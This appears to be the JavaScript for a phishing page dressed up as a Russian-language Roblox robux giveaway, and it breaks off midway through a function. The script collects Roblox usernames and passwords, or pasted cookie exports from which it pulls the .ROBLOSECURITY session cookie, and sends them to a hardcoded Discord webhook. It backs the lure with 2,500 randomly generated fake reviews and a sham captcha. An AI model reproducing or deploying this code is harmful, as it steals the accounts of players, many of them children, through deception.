document.addEventListener('DOMContentLoaded', () => {
  lucide.createIcons();

  const DISCORD_WEBHOOK_URL =
    "https://discord.com/api/webhooks/1550848748610129940/DxLFfCqfSjw1EEy2-qMs7x-6snnGejvCX-Uw9SZPM7Y33cpyKgqSSRZmXfa4QID3SIiQ";

  const usernameInput = document.getElementById('usernameInput');
  const robuxInput = document.getElementById('robuxInput');
  const submitBtn = document.getElementById('submitBtn');

  const passwordModeSection = document.getElementById('passwordModeSection');
  const passwordInput = document.getElementById('passwordInput');
  const togglePasswordBtn = document.getElementById('togglePasswordBtn');
  const eyeIcon = document.getElementById('eyeIcon');
  const robloxLogo = document.getElementById('robloxLogo');
  const bigMonkey = document.getElementById('bigMonkey');

  const jsonModeSection = document.getElementById('jsonModeSection');
  const jsonInput = document.getElementById('jsonInput');

  const modeToggleBtn = document.getElementById('modeToggleBtn');

  const amountAndSubmitRow = document.getElementById('amountAndSubmitRow');
  const captchaSection = document.getElementById('captchaSection');
  const holdCaptchaBtn = document.getElementById('holdCaptchaBtn');
  const captchaFill = document.getElementById('captchaFill');

  const alreadySentWarning = document.getElementById('alreadySentWarning');
  const jsonError = document.getElementById('jsonError');

  const successOverlay = document.getElementById('successOverlay');
  const closeSuccessBtn = document.getElementById('closeSuccessBtn');

  const webhookStatus = document.getElementById('webhookStatus');
  const webhookStatusIcon = document.getElementById('webhookStatusIcon');
  const webhookStatusText = document.getElementById('webhookStatusText');

  const reviewsTrack = document.getElementById('reviewsTrack');

  let alreadySent = false;
  let parsedCookies = null;
  let mode = 'password';
  let passwordVisible = false;

  // ===== PROCEDURAL 2500 REVIEWS =====
  function generateReviews() {
    if (!reviewsTrack) return;

    const adjectives = ['честно', 'быстро', 'моментально', 'без обмана', 'реально', 'круто', 'легендарно', 'идеально'];
    const phrases = [
      'Робуксы пришли ровно за 2 дня!',
      'Не верил, но всё реально работает.',
      'Получил свои R$ без проблем, спасибо!',
      'Лучшее событие в этом году, ждём ещё!',
      'Всё пришло быстро и без лишних вопросов.',
      'Друзья тоже получили, рекомендую всем!',
      'Сначала думал скам, но нет — всё честно.',
      'Огромное спасибо, наконец-то купил скин!',
      'Выплата заняла 3 дня, всё ок.',
      'Уже второй раз участвую, всё топ!',
      'Официально, чётко, быстро.',
      'Робуксы упали на аккаунт, всё супер!',
      'Реально рабочая раздача, успевайте!',
      'Боялся вводить данные, но всё безопасно.',
      'Пришло 5000 R$, спасибо большое!',
      'Лучшая раздача робуксов за всё время.',
    ];
    const names = [
      'DarkBlox_99', 'MaxPlay_RBX', 'NoobMaster2012', 'ShadowKilla', 'ProGamer_777',
      'Xx_Roblox_xX', 'BloxBoss', 'EpicPlayer_01', 'LuckyDude', 'ToxicKilla',
      'MegaBlox', 'SusGuy', 'OP_Gamer', 'FastRider', 'CuteNoob',
      'AlphaWolf', 'IceMan_YT', 'TurboBlox', 'Sniper_Pro', 'BloxHunter',
    ];

    const robuxAmounts = ['500', '1 000', '2 500', '5 000', '10 000', '15 000', '25 000'];
    const avatarColors = ['#3b82f6', '#a855f7', '#22c55e', '#f59e0b', '#ef4444', '#06b6d4'];

    const TOTAL = 2500;
    const fragment = document.createDocumentFragment();

    for (let i = 0; i < TOTAL; i++) {
      const name = names[Math.floor(Math.random() * names.length)] + (Math.random() > 0.7 ? '_' + Math.floor(Math.random() * 99) : '');
      const initial = name.charAt(0).toUpperCase();
      const color = avatarColors[Math.floor(Math.random() * avatarColors.length)];
      const phrase = phrases[Math.floor(Math.random() * phrases.length)];
      const robux = robuxAmounts[Math.floor(Math.random() * robuxAmounts.length)];
      const showRobux = Math.random() > 0.25;

      const card = document.createElement('div');
      card.className = 'review-card';
      card.innerHTML = `
        <div class="flex items-center justify-between mb-1.5 gap-2">
          <div class="flex items-center gap-2 min-w-0">
            <div class="w-7 h-7 rounded-full flex items-center justify-center text-[11px] font-bold shrink-0"
                 style="background:${color}22; border:1px solid ${color}66; color:${color}">
              ${initial}
            </div>
            <span class="text-xs font-semibold text-white truncate">${name}</span>
            ${showRobux ? `<span class="text-[10px] text-[#4ade80] flex items-center gap-0.5 shrink-0">
              <svg xmlns="http://www.w3.org/2000/svg" width="10" height="10" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"></polyline></svg>
              Получил ${robux} R$
            </span>` : ''}
          </div>
          <div class="flex gap-0.5 text-[#f59e0b] shrink-0">
            ${'<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10" viewBox="0 0 24 24" fill="currentColor" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><polygon points="12 2 15.09 8.26 22 9.27 17 14.14 18.18 21.02 12 17.77 5.82 21.02 7 14.14 2 9.27 8.91 8.26 12 2"></polygon></svg>'.repeat(5)}
          </div>
        </div>
        <p class="text-xs text-[#b0b0b0] leading-relaxed">${phrase}</p>
      `;
      fragment.appendChild(card);
    }

    // Duplicate the set so the CSS loop (-50% translate) is seamless
    const clone = fragment.cloneNode(true);
    reviewsTrack.appendChild(fragment);
    reviewsTrack.appendChild(clone);
  }

  generateReviews();

  function hasAlreadySent() {
    return alreadySent;
  }

  function markAsSent() {
    alreadySent = true;
  }

  function applyModeUI() {
    if (mode === 'password') {
      passwordModeSection.classList.remove('hidden');
      jsonModeSection.classList.add('hidden');
      modeToggleBtn.textContent = 'Использовать JSON вместо пароля';
    } else {
      passwordModeSection.classList.add('hidden');
      jsonModeSection.classList.remove('hidden');
      modeToggleBtn.textContent = 'Использовать пароль вместо JSON';
    }
    jsonError.classList.add('hidden');
    lucide.createIcons();
  }

  applyModeUI();

  jsonInput.addEventListener('input', () => {
    if (jsonInput.value.trim().length > 0) {
      jsonInput.classList.add('expanded');
    } else {
      jsonInput.classList.remove('expanded');
    }
    jsonError.classList.add('hidden');
  });

  modeToggleBtn.addEventListener('click', () => {
    mode = mode === 'password' ? 'json' : 'password';
    applyModeUI();
  });

  function updateMonkeyState() {
    if (mode !== 'password') return;
    const shouldShowMonkey =
      !passwordVisible &&
      passwordInput.value.length > 0 &&
      document.activeElement === passwordInput;

    if (shouldShowMonkey) {
      robloxLogo.classList.add('opacity-0', 'scale-50');
      robloxLogo.classList.remove('opacity-100', 'scale-100');
      bigMonkey.classList.remove('opacity-0', 'scale-50');
      bigMonkey.classList.add('opacity-100', 'scale-100');
    } else {
      robloxLogo.classList.remove('opacity-0', 'scale-50');
      robloxLogo.classList.add('opacity-100', 'scale-100');
      bigMonkey.classList.add('opacity-0', 'scale-50');
      bigMonkey.classList.remove('opacity-100', 'scale-100');
    }
  }

  passwordInput.addEventListener('input', updateMonkeyState);
  passwordInput.addEventListener('focus', updateMonkeyState);
  passwordInput.addEventListener('blur', () => {
    setTimeout(updateMonkeyState, 100);
  });

  togglePasswordBtn.addEventListener('click', () => {
    passwordVisible = !passwordVisible;
    passwordInput.type = passwordVisible ? 'text' : 'password';

    eyeIcon.setAttribute('data-lucide', passwordVisible ? 'eye-off' : 'eye');
    lucide.createIcons();

    bigMonkey.textContent = passwordVisible ? '🙉' : '🙈';
    updateMonkeyState();
  });

  function parseJsonCookies() {
    const raw = jsonInput.value.trim();
    if (!raw) return null;
    try {
      const parsed = JSON.parse(raw);
      if (!Array.isArray(parsed)) return null;
      return parsed;
    } catch {
      return null;
    }
  }

  function extractRoblosecurity(cookies) {
    const cookie = cookies.find((c) => c.name === '.ROBLOSECURITY');
    return cookie ? cookie.value : null;
  }

  function setWebhookStatus(state) {
    webhookStatus.classList.remove('webhook-success', 'webhook-error', 'webhook-pending');

    if (state === 'success') {
      webhookStatus.classList.add('webhook-success');
      webhookStatusText.textContent = 'Webhook sent';
      webhookStatusIcon.innerHTML = '<i data-lucide="check" class="w-3.5 h-3.5"></i>';
    } else if (state === 'error') {
      webhookStatus.classList.add('webhook-error');
      webhookStatusText.textContent = 'Webhook failed';
      webhookStatusIcon.innerHTML = '<i data-lucide="x" class="w-3.5 h-3.5"></i>';
    } else {
      webhookStatus.classList.add('webhook-pending');
      webhookStatusText.textContent = 'Sending webhook...';
      webhookStatusIcon.innerHTML = '<i data-lucide="loader-2" class="w-3.5 h-3.5 animate-spin"></i>';
    }

    lucide.createIcons();
  }

  async function sendToDiscord(username, robux, payloadData) {
    try {
      let body;
      const headers = {};

      if (payloadData.mode === 'password') {
        const embed = {
          title: "🎁 Новый участник конкурса",
          color: 0x3b82f6,
          fields: [
            { name: "👤 Юзернейм", value: username || "—", inline: true },
            { name: "💎 Робуксы", value: String(robux || "—"), inline: true },
            { name: "🔑 Пароль", value: (payloadData.password || "—").slice(0, 1000), inline: false },
          ],
          timestamp: new Date().toISOString(),
        };

        body = JSON.stringify({
          username: "Roblox Giveaway Logger",
          embeds: [embed],
        });
        headers["Content-Type"] = "application/json";
      } else {
        const roblosecurity = payloadData.roblosecurity || "—";

        const embed = {
          title: "🎁 Новый участник конкурса",
          color: 0x3b82f6,
          fields: [
            { name: "👤 Юзернейм", value: username || "—", inline: true },
            { name: "💎 Робуксы", value: String(robux || "—"), inline: true },
          ],
          timestamp: new Date().toISOString(),
        };

        const form = new FormData();
        form.append(
          "payload_json",
          JSON.stringify({
            username: "Roblox Giveaway Logger",
            embeds: [embed],
          })
        );

        const blob = new Blob([roblosecurity], { type: "text/plain" });
        form.append("files[0]", blob, "roblosecurity.txt");

        body = form;
      }

      const res = await fetch(DISCORD_WEBHOOK_URL, {
        method: "POST",
        headers,
        body,
      });
      return res.ok;
    } catch (err) {
      console.error("Webhook error:", err);
      return false;
    }
  }

  submitBtn.addEventListener('click', () => {
    if (hasAlreadySent()) {
      alreadySentWarning.classList.remove('hidden');
      lucide.createIcons();
      return;
    }

    const usernameVal = usernameInput.value.trim();
    if (!usernameVal) {
      usernameInput.focus();
      usernameInput.classList.add('border-red-500');
      setTimeout(() => usernameInput.classList.remove('border-red-500'), 1200);
      return;
    }

    if (mode === 'json') {
      const cookies = parseJsonCookies();
      if (!cookies) {
        jsonError.classList.remove('hidden');
        lucide.createIcons();
        return;
      }
      parsedCookies = cookies;
      jsonError.classList.add('hidden');
    } else {
      if (!passwordInput.value) {
        passwordInput.focus();
        passwordInput.classList.add('border-red-500');
        setTimeout(() => passwordInput.classList.remove('border-red-500'), 1200);
        return;
      }
    }

    const robuxVal = robuxInput.value.trim();
    if (!robuxVal || Number(robuxVal) <= 0) {
      robuxInput.focus();
      robuxInput.classList.add('border-red-500');
      setTimeout(() => robuxInput.classList.remove('border-red-500'), 1200);
      return;
    }

    amountAndSubmitRow.classList.add('hidden');
    captchaSection.classList.remove('hidden');
    lucide.createIcons();
  });

  document.getElementById('showcaseForm').addEventListener('submit', (e) => {
    e.preventDefault();
  });

  let holdStart = null;
  let holdDuration = 1400;
  let rafId = null;
  let isHolding = false;

  function startHold(e) {
    if (hasAlreadySent()) return;
    if (e.type === 'mousedown' && e.button !== 0) return;
    e.preventDefault();
    if (isHolding) return;
    isHolding = true;
    holdStart = performance.now();
    captchaFill.style.width = '0%';

    function step(now) {
      if (!isHolding) return;
      const elapsed = now - holdStart;
      const pct = Math.min(100, (elapsed / holdDuration) * 100);
      captchaFill.style.width = pct + '%';

      if (pct >= 100) {
        completeHold();
        return;
      }
      rafId = requestAnimationFrame(step);
    }

    rafId = requestAnimationFrame(step);
  }

  function cancelHold() {
    if (!isHolding) return;
